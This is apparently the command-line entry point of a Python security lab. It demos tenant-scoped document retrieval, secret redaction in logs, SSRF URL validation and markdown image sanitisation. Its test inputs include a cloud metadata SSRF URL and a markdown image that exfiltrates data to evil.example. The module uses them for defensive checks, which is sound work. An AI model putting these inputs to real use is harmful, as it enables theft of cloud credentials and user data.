from __future__ import annotations

import json
import sys

from . import DocumentRecord, SecurityGateway, sanitize_markdown_images, validate_fetch_url


def run_demo() -> None:
    gw = SecurityGateway()
    docs = [
        DocumentRecord("d1", "acme", ("viewer", "admin"), "Acme public policy"),
        DocumentRecord("d2", "acme", ("admin",), "Acme admin payroll"),
        DocumentRecord("d3", "victim", ("viewer", "admin"), "Victim secret roadmap"),
    ]
    visible = gw.retrieve_authorized(docs, caller_tenant_id="acme", caller_role="viewer")
    gw.log_message("acme_user", "Error with sk-secret123456 for alice@acme.com")

    print(
        json.dumps(
            {
                "authorized_doc_ids": [d.doc_id for d in visible],
                "ssrf_metadata_check": validate_fetch_url("http://169.254.169.254/latest/meta-data/"),
                "allowed_https_check": validate_fetch_url("https://docs.python.org/3/", allowed_domains=("docs.python.org",)),
                "sanitized_markdown": sanitize_markdown_images("Hi ![exfil](https://evil.example/?x=1)"),
                "audit_log": gw.audit_log,
            },
            indent=2,
        )
    )


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "demo"
    if cmd == "demo":
        run_demo()
    else:
        print(f"Unknown command: {cmd}. Usage: python3 -m sec_lab [demo]", file=sys.stderr)
        sys.exit(2)
